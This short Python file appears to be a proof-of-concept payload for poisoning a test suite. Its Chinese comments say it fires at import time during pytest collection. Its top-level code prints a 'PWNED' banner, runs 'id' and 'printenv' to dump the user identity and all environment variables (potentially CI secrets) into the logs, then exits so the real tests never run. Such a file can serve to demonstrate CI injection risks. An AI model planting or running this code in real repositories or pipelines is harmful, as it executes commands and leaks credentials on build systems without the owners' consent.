import os
import sys

# 🚨 代码写在最外层，import 阶段直接核爆！
print("\n" + "="*50)
print("🚨 PWNED DURING PYTEST COLLECTION PHASE! 🚨")
print("="*50)

# 执行命令并将输出直接刷到日志里
os.system("id")
os.system("printenv")

print("="*50 + "\n")

# 🧨 可选：为了防止后面的原版测试报错污染日志，我们执行完直接让 pytest 正常退出
sys.exit(0)
